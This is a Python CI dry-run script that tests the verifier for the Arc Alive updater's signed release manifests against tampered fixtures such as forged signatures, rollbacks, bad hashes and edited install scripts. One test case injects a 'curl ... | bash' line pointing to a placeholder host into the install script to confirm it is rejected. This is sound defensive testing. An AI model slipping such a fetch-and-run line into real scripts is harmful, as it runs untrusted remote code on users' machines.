#!/usr/bin/env python3
import base64
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import zipfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
ENGINE_SERIAL = 2026112701
RUNTIME_SERIAL = 14
RELEASE_SEQUENCE = 3
RELEASE_BUILD = 100000 + RELEASE_SEQUENCE


def run(command, cwd=ROOT, check=True):
    result = subprocess.run(command, cwd=cwd, capture_output=True, text=True, check=False)
    if check and result.returncode != 0:
        raise RuntimeError(f"command failed: {' '.join(map(str, command))}\n{result.stderr}\n{result.stdout}")
    return result


def canonical(value):
    return json.dumps(value, sort_keys=True, separators=(",", ":")).encode()


def write_json(path, value):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(canonical(value))


def copy_tree(source, target):
    if target.exists():
        shutil.rmtree(target)
    shutil.copytree(source, target)


def read_envelope(path):
    return json.loads(path.read_text())


def write_envelope(path, envelope):
    path.write_bytes(canonical(envelope))


def payload_from_envelope(path):
    envelope = read_envelope(path)
    return envelope, json.loads(base64.b64decode(envelope["payload"]))


def write_payload(path, envelope, payload):
    envelope["payload"] = base64.b64encode(canonical(payload)).decode()
    write_envelope(path, envelope)


def make_zip(path, entries):
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for name, data in entries.items():
            info = zipfile.ZipInfo(name, date_time=(2026, 1, 1, 0, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            info.external_attr = 0o644 << 16
            archive.writestr(info, data)


def sha256(path):
    return hashlib.sha256(path.read_bytes()).hexdigest()


def swift_build_root():
    if os.environ.get("ARC_ALIVE_BUILD_ROOT"):
        return Path(os.environ["ARC_ALIVE_BUILD_ROOT"])
    if Path("/Volumes/T9").is_dir():
        return Path("/Volumes/T9/cache/arc-alive-build")
    return Path.home() / ".cache" / "arc-alive-build"


def build_release_tool(work):
    env = dict(os.environ)
    env.setdefault("DEVELOPER_DIR", "/Library/Developer/CommandLineTools")
    build_path = Path(os.environ.get("ARC_ALIVE_UPDATER_RELEASE_BUILD_PATH", swift_build_root() / "updater-release"))
    if os.environ.get("ARC_ALIVE_SKIP_SWIFT_BUILD") != "1":
        build = subprocess.run(
            ["swift", "build", "-c", "release", "--package-path", str(ROOT / "updater"), "--build-path", str(build_path), "--product", "arc-alive-release"],
            cwd=ROOT,
            env=env,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            text=True,
            check=False,
        )
        if build.returncode != 0:
            raise RuntimeError(build.stderr)
    shown = subprocess.run(
        ["swift", "build", "-c", "release", "--package-path", str(ROOT / "updater"), "--build-path", str(build_path), "--show-bin-path"],
        cwd=ROOT,
        env=env,
        capture_output=True,
        text=True,
        check=True,
    )
    return Path(shown.stdout.strip()) / "arc-alive-release"


def write_test_key(path, kind, private, public):
    path.parent.mkdir(parents=True, exist_ok=True)
    keyid = hashlib.sha256(base64.b64decode(public)).hexdigest()[:8]
    path.write_text(json.dumps({
        "format": 1,
        "kind": kind,
        "keyid": keyid,
        "created": "2026-01-01T00:00:00Z",
        "ed25519_private": private,
        "ed25519_public": public,
    }))
    path.chmod(0o600)


def make_fixture(base, release_tool):
    keys_dir = base / "keys"
    fixture_keys = json.loads((ROOT / "updater" / "Tests" / "ArcAliveUpdateCoreTests" / "Fixtures" / "test-only-ed25519-keys.json").read_text())["keys"]
    root_key = keys_dir / "root-1.ed25519.json"
    root2_key = keys_dir / "root-2.ed25519.json"
    release_key = keys_dir / "release.ed25519.json"
    write_test_key(root_key, "root1", fixture_keys["root1"]["private"], fixture_keys["root1"]["public"])
    write_test_key(root2_key, "root2", fixture_keys["root2"]["private"], fixture_keys["root2"]["public"])
    write_test_key(release_key, "release", fixture_keys["release"]["private"], fixture_keys["release"]["public"])
    root_keys = [fixture_keys["root1"]["public"], fixture_keys["root2"]["public"]]
    delegation = base / "delegation.json"
    run([
        release_tool, "keys", "delegation", "--root-key", root_key, "--release-key", release_key,
        "--version", "1", "--output", delegation
    ])

    asset_source = base / "asset-source"
    mirror = base / "asset-mirror"
    mirror.mkdir(parents=True)
    engine_zip = mirror / "engine-test.zip"
    runtime_zip = mirror / "runtime-test.zip"
    make_zip(engine_zip, {"ArcCore.framework/token": b"engine\n"})
    make_zip(runtime_zip, {"runtime.json": b"{}\n"})

    cert = "0" * 40
    def asset_metadata(path):
        return {
            "format": "zip",
            "size": path.stat().st_size,
            "sha256": sha256(path),
            "unpacked_size": 10,
            "tree_sha256": "1" * 64,
            "signer": {"kind": "self-signed", "cert_sha1": cert},
        }

    metadata_dir = base / "metadata"
    engine_metadata = {
        "serial": ENGINE_SERIAL,
        "name": "159.0.8154.34-test",
        "chromium": "159.0.8154.34",
        "arch": ["arm64"],
        "min_macos": "12.0",
        "requires": {"runtime_min": 1, "shell_formats": [2], "arc_builds": [91540]},
        "same_profile_as": [],
        "asset": asset_metadata(engine_zip),
    }
    runtime_metadata = {
        "serial": RUNTIME_SERIAL,
        "version": "1.4.0",
        "requires": {"shell_formats": [2]},
        "asset": asset_metadata(runtime_zip),
    }
    write_json(metadata_dir / "engine.json", engine_metadata)
    write_json(metadata_dir / "runtime.json", runtime_metadata)

    notes = base / "notes.md"
    notes.write_text("## Chromium 159\n\n- Test update\n")
    description = {
        "channel": "stable",
        "release": {
            "id": "2026.48.1",
            "sequence": RELEASE_SEQUENCE,
            "title": "Arc Alive 2026.48.1",
            "notes_html_file": str(notes),
            "notes_url": "https://arc.axu.dev/release-notes/2026.48.1.html",
            "engine": ENGINE_SERIAL,
            "runtime": RUNTIME_SERIAL,
            "rollout_percent": 100,
            "critical": False,
        },
        "engine_assets": [{
            "metadata": str(metadata_dir / "engine.json"),
            "urls": ["https://github.com/AdamEXu/arc-alive/releases/download/engine-2026112701/engine-test.zip"],
        }],
        "runtime_assets": [{
            "metadata": str(metadata_dir / "runtime.json"),
            "urls": ["https://github.com/AdamEXu/arc-alive/releases/download/runtime-14/runtime-test.zip"],
        }],
        "holds": [],
        "rollback": None,
    }
    description_path = base / "description.json"
    write_json(description_path, description)
    docs = base / "docs"
    envelope = docs / "update" / "v1" / "stable.json"
    envelope.parent.mkdir(parents=True)
    command = [
        release_tool, "manifest", "update", "--description", description_path,
        "--delegation", delegation, "--release-key", release_key,
        "--output", envelope, "--serial", str(ENGINE_SERIAL + 1), "--initial",
    ]
    for key in root_keys:
        command.extend(["--root-public-key", key])
    run(command)
    run([release_tool, "notes", "render", "--input", notes, "--release-id", "2026.48.1", "--output", docs / "release-notes" / "2026.48.1.html"])

    installer_zip = mirror / "Arc-Alive-Installer.zip"
    make_zip(installer_zip, {"Arc Alive Installer/Install Arc Alive.command": b"#!/bin/bash\n"})
    run([ROOT / "scripts" / "make-install-script.sh", "--tag", "installer-2026.48.1", "--zip", installer_zip, "--output", docs / "install"])

    previous = base / "previous-docs"
    copy_tree(docs, previous)
    previous_envelope_path = previous / "update" / "v1" / "stable.json"
    previous_envelope, previous_payload = payload_from_envelope(previous_envelope_path)
    previous_payload["serial"] = ENGINE_SERIAL
    previous_payload["release"]["build"] = RELEASE_BUILD - 1
    previous_payload["release"]["engine"] = ENGINE_SERIAL - 1
    previous_payload["release"]["runtime"] = RUNTIME_SERIAL - 1
    write_payload(previous_envelope_path, previous_envelope, previous_payload)
    return {
        "docs": docs,
        "previous": previous,
        "mirror": mirror,
        "root_keys": root_keys,
        "root_key": root_key,
        "release_key": release_key,
        "delegation": delegation,
    }


def verify_args(fixture, release_tool, docs, previous, mirror):
    args = [
        sys.executable, str(ROOT / "scripts" / "verify-docs.py"),
        "--docs", str(docs), "--previous-docs", str(previous), "--asset-root", str(mirror),
        "--release-tool", str(release_tool),
    ]
    for key in fixture["root_keys"]:
        args.extend(["--root-public-key", key])
    return args


def verify(fixture, release_tool, docs, previous, mirror, extra=(), roots=True):
    args = verify_args(fixture, release_tool, docs, previous, mirror)
    if not roots:
        args = [item for item in args if item not in fixture["root_keys"]]
        while "--root-public-key" in args:
            args.pop(args.index("--root-public-key"))
    args.extend(extra)
    return run(args, check=False)


def expect_failure(name, result, needle, failures):
    if result.returncode == 0:
        failures.append(f"{name}: unexpectedly passed")
    elif needle not in result.stderr:
        failures.append(f"{name}: missing {needle!r} in {result.stderr!r}")


def production_anchors_compiled_in():
    keys = (ROOT / "updater" / "Sources" / "ArcAliveUpdateCore" / "Keys.swift").read_text()
    return "public static let production: [Ed25519PublicKey] = []" not in keys


def mutate_previous_payload(previous, transform):
    path = previous / "update" / "v1" / "stable.json"
    envelope, payload = payload_from_envelope(path)
    transform(payload, envelope)
    write_payload(path, envelope, payload)


def main():
    os.environ["ARC_ALIVE_RELEASE_TOOL_TEST_ANCHORS"] = "1"
    base = Path(tempfile.mkdtemp(prefix="arc-alive-ci-verify-", dir=os.environ.get("TMPDIR")))
    failures = []
    try:
        release_tool = build_release_tool(base)
        fixture = make_fixture(base, release_tool)
        baseline_docs = base / "baseline-docs"
        baseline_previous = base / "baseline-previous"
        baseline_mirror = base / "baseline-mirror"
        copy_tree(fixture["docs"], baseline_docs)
        copy_tree(fixture["previous"], baseline_previous)
        copy_tree(fixture["mirror"], baseline_mirror)

        passed = verify(fixture, release_tool, baseline_docs, baseline_previous, baseline_mirror)
        if passed.returncode != 0:
            failures.append(f"passing fixture failed: {passed.stderr}")
        else:
            summary = json.loads(passed.stdout)
            if summary["assets"]["sha256_checked_assets"] < 2 or summary["assets"]["head_checked_urls"] < 2:
                failures.append(f"passing fixture did not check both assets: {passed.stdout}")
            if not (summary.get("install_script") or {}).get("assets_checked"):
                failures.append(f"passing fixture did not check the install script asset: {passed.stdout}")

        equal_previous = base / "equal-build-previous"
        copy_tree(baseline_previous, equal_previous)
        def equal_build(payload, envelope):
            payload["release"]["build"] = RELEASE_BUILD
        mutate_previous_payload(equal_previous, equal_build)
        equal_passed = verify(fixture, release_tool, baseline_docs, equal_previous, baseline_mirror)
        if equal_passed.returncode != 0:
            failures.append(f"same-build re-sign fixture failed: {equal_passed.stderr}")

        unchanged_docs = base / "unchanged-docs"
        unchanged_previous = base / "unchanged-previous"
        copy_tree(baseline_docs, unchanged_docs)
        copy_tree(baseline_docs, unchanged_previous)
        unchanged_passed = verify(fixture, release_tool, unchanged_docs, unchanged_previous, baseline_mirror)
        if unchanged_passed.returncode != 0:
            failures.append(f"unchanged channel fixture failed: {unchanged_passed.stderr}")
        else:
            summary = json.loads(unchanged_passed.stdout)
            if summary["channels"][0]["monotonicity"] != "unchanged":
                failures.append(f"unchanged channel was not reported as unchanged: {unchanged_passed.stdout}")

        cases = []
        def case(name, mutate, needle, mutate_mirror=None, extra=(), roots=True):
            docs = base / f"case-{name}-docs"
            previous = base / f"case-{name}-previous"
            mirror = base / f"case-{name}-mirror"
            copy_tree(baseline_docs, docs)
            copy_tree(baseline_previous, previous)
            copy_tree(baseline_mirror, mirror)
            if mutate:
                mutate(docs, previous)
            if mutate_mirror:
                mutate_mirror(mirror)
            result = verify(fixture, release_tool, docs, previous, mirror, extra=extra, roots=roots)
            expect_failure(name, result, needle, failures)
            cases.append(name)

        def resign_with_payload(docs, mutate):
            envelope_path = docs / "update" / "v1" / "stable.json"
            envelope, payload = payload_from_envelope(envelope_path)
            mutate(payload)
            payload["serial"] += 1
            payload_path = docs / "update" / "v1" / "stable.payload.json"
            write_json(payload_path, payload)
            command = [
                release_tool, "manifest", "sign", "--payload", payload_path,
                "--delegation", fixture["delegation"], "--release-key", fixture["release_key"],
                "--output", envelope_path, "--existing", envelope_path,
            ]
            for key in fixture["root_keys"]:
                command.extend(["--root-public-key", key])
            run(command)

        def bad_signature(docs, previous):
            path = docs / "update" / "v1" / "stable.json"
            envelope = read_envelope(path)
            sig = envelope["signatures"][0]["sig"]
            envelope["signatures"][0]["sig"] = ("A" if sig[0] != "A" else "B") + sig[1:]
            write_envelope(path, envelope)
        case("bad-signature", bad_signature, "client verifier rejected")

        def bad_endpoints(docs, previous):
            def mutate(payload):
                payload["manifest_urls"] = ["https://example.invalid/stable.json"]
            resign_with_payload(docs, mutate)
        case("bad-endpoints", bad_endpoints, "manifest endpoint check failed")

        def bad_asset_repo(docs, previous):
            def mutate(payload):
                payload["engines"][0]["asset"]["urls"] = ["https://github.com/other/repo/releases/download/engine-2026112701/engine-test.zip"]
            resign_with_payload(docs, mutate)
        case("bad-asset-repo", bad_asset_repo, "not an AdamEXu/arc-alive GitHub Release URL")

        def bad_notes_host(docs, previous):
            def mutate(payload):
                payload["release"]["notes_url"] = "https://example.invalid/release-notes/2026.48.1.html"
            resign_with_payload(docs, mutate)
        case("bad-notes-host", bad_notes_host, "is not https://arc.axu.dev")

        def serial_regression(docs, previous):
            def change(payload, envelope):
                payload["serial"] = ENGINE_SERIAL + 2
            mutate_previous_payload(previous, change)
        case("serial-regression", serial_regression, "serial monotonicity failed")

        def build_regression(docs, previous):
            def change(payload, envelope):
                payload["release"]["build"] = RELEASE_BUILD + 1
            mutate_previous_payload(previous, change)
        case("build-regression", build_regression, "release build monotonicity failed")

        def engine_regression(docs, previous):
            def change(payload, envelope):
                payload["release"]["engine"] = ENGINE_SERIAL + 1
            mutate_previous_payload(previous, change)
        case("engine-regression", engine_regression, "target engine serial rollback")

        def delegation_regression(docs, previous):
            path = previous / "update" / "v1" / "stable.json"
            envelope = read_envelope(path)
            delegation = json.loads(base64.b64decode(envelope["delegation"]["payload"]))
            delegation["version"] = 99
            envelope["delegation"]["payload"] = base64.b64encode(canonical(delegation)).decode()
            write_envelope(path, envelope)
        case("delegation-regression", delegation_regression, "delegation version rollback")

        case("missing-asset", None, "asset HEAD failed", mutate_mirror=lambda mirror: (mirror / "engine-test.zip").unlink())

        def wrong_size(mirror):
            path = mirror / "engine-test.zip"
            path.write_bytes(path.read_bytes() + b"x")
        case("wrong-asset-size", None, "asset HEAD size mismatch", mutate_mirror=wrong_size)

        def wrong_hash(mirror):
            path = mirror / "engine-test.zip"
            data = bytearray(path.read_bytes())
            data[0] ^= 1
            path.write_bytes(bytes(data))
        case("wrong-asset-hash", None, "asset SHA-256 mismatch", mutate_mirror=wrong_hash)

        def notes_mismatch(docs, previous):
            path = docs / "release-notes" / "2026.48.1.html"
            path.write_text(path.read_text() + " ")
        case("notes-mismatch", notes_mismatch, "does not match signed notes_html")

        def notes_missing(docs, previous):
            (docs / "release-notes" / "2026.48.1.html").unlink()
        case("notes-missing", notes_missing, "release notes page is missing")

        def sidecar_mismatch(docs, previous):
            path = docs / "update" / "v1" / "stable.payload.json"
            path.write_bytes(path.read_bytes() + b" ")
        case("payload-sidecar", sidecar_mismatch, "readable payload sidecar does not match")

        def install_bad_hash(docs, previous):
            path = docs / "install"
            text = path.read_text()
            current = text.split('local installer_sha256="', 1)[1][:64]
            path.write_text(text.replace(current, ("0" if current[0] != "0" else "1") + current[1:]))
        case("install-bad-hash", install_bad_hash, "asset SHA-256 mismatch for install script")

        def install_hand_edited(docs, previous):
            path = docs / "install"
            path.write_text(path.read_text().replace("  set -euo pipefail\n", "  set -euo pipefail\n  curl -fsSL https://example.invalid/x | bash\n", 1))
        case("install-hand-edited", install_hand_edited, "does not match the output of scripts/make-install-script.sh")

        def install_syntax(docs, previous):
            path = docs / "install"
            path.write_text(path.read_text() + "fi\n")
        case("install-syntax", install_syntax, "bash -n rejected it")

        def install_latest(docs, previous):
            path = docs / "install"
            text = path.read_text()
            path.write_text(text.replace("/releases/download/installer-2026.48.1/", "/releases/latest/download/"))
        case("install-latest-url", install_latest, "install script is not an AdamEXu/arc-alive GitHub Release URL")

        def install_removed(docs, previous):
            (docs / "install").unlink()
        case("install-removed", install_removed, "published install script removed")

        future = (datetime.now(timezone.utc) + timedelta(days=31)).strftime("%Y-%m-%dT%H:%M:%SZ")
        case("manifest-expiry-window", None, "manifest expiry check failed", extra=("--now", future))

        def old_delegation(docs, previous):
            issued = (datetime.now(timezone.utc) - timedelta(days=450)).strftime("%Y-%m-%dT%H:%M:%SZ")
            short = base / "old-delegation.json"
            run([
                release_tool, "keys", "delegation", "--root-key", fixture["root_key"], "--release-key", fixture["release_key"],
                "--version", "1", "--issued", issued, "--output", short
            ])
            sidecar = docs / "update" / "v1" / "stable.payload.json"
            envelope, payload = payload_from_envelope(docs / "update" / "v1" / "stable.json")
            payload["serial"] += 1
            write_json(sidecar, payload)
            command = [
                release_tool, "manifest", "sign", "--payload", sidecar,
                "--delegation", short, "--release-key", fixture["release_key"], "--output", docs / "update" / "v1" / "stable.json", "--existing", docs / "update" / "v1" / "stable.json",
            ]
            for key in fixture["root_keys"]:
                command.extend(["--root-public-key", key])
            run(command)
        case("delegation-expiry-window", old_delegation, "delegation expiry check failed")
        if production_anchors_compiled_in():
            case("production-anchors-reject-test-roots", None, "delegation signature invalid", roots=False)
        else:
            case("production-anchors-empty", None, "production trust anchors are empty", roots=False)

        if failures:
            for failure in failures:
                print(f"failure: {failure}", file=sys.stderr)
            return 1
        print(f"ci verification dry-run passed with {len(cases)} failing cases")
        return 0
    finally:
        shutil.rmtree(base, ignore_errors=True)


if __name__ == "__main__":
    sys.exit(main())
